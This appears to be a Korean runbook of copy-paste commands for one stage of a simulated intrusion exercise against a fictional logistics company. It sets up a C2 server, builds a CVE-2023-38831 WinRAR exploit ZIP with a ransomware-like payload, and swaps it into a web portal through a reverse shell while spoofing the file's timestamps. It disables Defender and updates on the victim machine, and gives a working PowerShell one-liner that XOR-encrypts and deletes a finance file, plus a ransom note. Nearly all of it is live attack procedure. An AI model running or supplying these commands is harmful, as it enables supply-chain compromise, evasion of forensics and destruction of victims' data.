# Stage 4 — 복붙 명령어 모음

> 1단계 웹 EC2 리버스셸 + 3단계 PtH DA cmd 세션이 살아 있어야 한다. 순서대로 복사-붙여넣기.

---

## 0. 사전 준비 (Kali)

C2 HTTP 서버 확인 (이미 올라와 있으면 스킵):

```
ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "cd /tmp && python3 -m http.server 8080 &"
```

---

## 1. 워터링홀 ZIP 빌드 (Kali)

SKYLOCK 랜섬웨어 모사 페이로드가 포함된 CVE-2023-38831 ZIP 생성:

```
cd ~/skylogis-killchain && bash stage4-wateringhole-supply/01-build-watering-zip.sh
```

빌드 결과 확인:

```
sha256sum ~/skylogis-killchain/stage4-wateringhole-supply/build/skylogis_waybill_form.zip
```

> 해시 기록해둘 것 — 웹 EC2 교체 후 대조용.

C2에 업로드:

```
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/stage4-wateringhole-supply/build/skylogis_waybill_form.zip ubuntu@43.201.74.223:/tmp/skylogis_waybill_form.zip
```

C2 해시 대조:

```
ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "sha256sum /tmp/skylogis_waybill_form.zip"
```

---

## 2. 포털 다운로드 파일 교체 (웹 EC2 셸)

> 1단계에서 유지 중인 리버스셸에서 수행. 셸이 끊겼으면 1단계 재연결.

A4-01: 원본 해시 기록:

```
sha256sum /var/www/skylogis/downloads/skylogis_waybill_form.zip
```

A4-02: C2에서 다운로드 + 교체:

```
curl -s http://10.30.10.20:8080/skylogis_waybill_form.zip -o /tmp/skylogis_waybill_form.zip
sha256sum /tmp/skylogis_waybill_form.zip
```

```
cp /var/www/skylogis/downloads/skylogis_waybill_form.zip /var/www/skylogis/downloads/skylogis_waybill_form.zip.bak
cp /tmp/skylogis_waybill_form.zip /var/www/skylogis/downloads/skylogis_waybill_form.zip
```

A4-03: mtime 조작 (ctime은 바뀜 → 포렌식 포인트):

```
touch -r /var/www/skylogis/downloads/skylogis_waybill_form.zip.bak /var/www/skylogis/downloads/skylogis_waybill_form.zip
stat /var/www/skylogis/downloads/skylogis_waybill_form.zip
```

교체 확인:

```
sha256sum /var/www/skylogis/downloads/skylogis_waybill_form.zip
```

> Kali에서 빌드한 해시와 일치해야 함.

---

## 3. 거래처 VM 다운로드 (거래처 단말)

> 별도 Windows VM 생성. WinRAR 6.22 이하 설치 필요 (CVE-2023-38831).

### 3-1. 거래처 VM 준비

1. Windows 10/11 VM 생성
2. WinRAR 6.22 이하 설치 (6.1 사용 가능)
3. Windows Defender 실시간 보호 끄기
4. Windows Update 중지:

```
net stop wuauserv
sc config wuauserv start=disabled
```

5. 더미 문서 생성 (`Documents` 폴더에 `.xlsx`, `.docx`, `.pdf` 등)

### 3-2. 다운로드 + CVE 트리거

1. 브라우저에서 `https://skylogis.co/downloads/` 접속
2. `skylogis_waybill_form.zip` 다운로드
3. WinRAR로 열기 → PDF 더블클릭
4. `.cmd` 페이로드 실행 → SKYLOCK 랜섬웨어 모사 발동

> Windows Defender가 켜져 있으면 `.cmd` 페이로드를 차단할 수 있다. 이것 자체가 CVE 트리거 증거 (WinRAR이 폴더 내 .cmd를 실행 시도함).

---

## 4. 결산 파일 XOR 암호화 (SKY-DC01 — PtH cmd)

> 3단계에서 획득한 PtH cmd 세션에서 수행. `dir \\SKY-DC01\C$\Finance\`로 접근 확인 후 진행.

A4-05: XOR 암호화 (키 `0x5B`, D-56):

```
powershell -Command "$k=0x5B; $f='\\SKY-DC01\C$\Finance\skygroup_settlement_202612.xlsx'; $b=[IO.File]::ReadAllBytes($f); for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor $k}; [IO.File]::WriteAllBytes($f+'.SKYLOCK',$b); Remove-Item $f -Force; Write-Host '[SKYLOCK] done' $b.Length 'bytes'"
```

랜섬노트 생성:

```
powershell -Command "'=== SKYLOCK ===`r`nAll files have been encrypted with AES-256.`r`nDo not attempt to decrypt — you will destroy your data.`r`nYour ID: SKL-4A7F-91DC-003B`r`nContact: http://skylockqz3g7bvyp4lrejoi5e6mncge3rk7p2wbdqy.onion`r`nBackup: skylock.decrypt@tutamail.com`r`nTransfer 3.5 BTC to: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4`r`nDeadline: 72 hours. After that, price doubles.`r`n=== SKYLOCK ===' | Out-File '\\SKY-DC01\C$\Finance\README_SKYLOCK.txt' -Encoding utf8"
```

확인:

```
dir \\SKY-DC01\C$\Finance\
```

> `skygroup_settlement_202612.xlsx.SKYLOCK` + `README_SKYLOCK.txt` 존재 확인.

### 원복 (필요시)

XOR은 같은 키로 두 번 하면 원본:

```
powershell -Command "$k=0x5B; $f='\\SKY-DC01\C$\Finance\skygroup_settlement_202612.xlsx'; $e=$f+'.SKYLOCK'; $b=[IO.File]::ReadAllBytes($e); for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor $k}; [IO.File]::WriteAllBytes($f,$b); Remove-Item $e -Force; Write-Host '[복원 완료]'"
```

```
del \\SKY-DC01\C$\Finance\README_SKYLOCK.txt
```

---

## 완료 확인

- [x] 워터링홀 ZIP 빌드 (SKYLOCK 페이로드 포함)
- [x] C2 업로드 + 해시 대조
- [x] 포털 다운로드 파일 교체 + mtime 조작
- [x] 거래처 VM 다운로드 + CVE-2023-38831 트리거
- [x] 결산 파일 XOR 암호화 (`0x5B`, D-56) + 랜섬노트
- [ ] A4-06 모기업 제출 모사 — 생략 (포렌식에서 해시 비교로 탐지)

---

## 참고: 해시 기록

| 파일 | SHA-256 |
|------|---------|
| 원본 포털 ZIP | `fe16b0521651eecdfb442d8c97e32c9e78eddc860d6ffa03f6e922f187dca266` |
| SKYLOCK 모사 ZIP | `d0ada8c9b9a31930b40d5c9af0d26abfbc78e2cc2a7ddd96361f4e860978a7ec` |
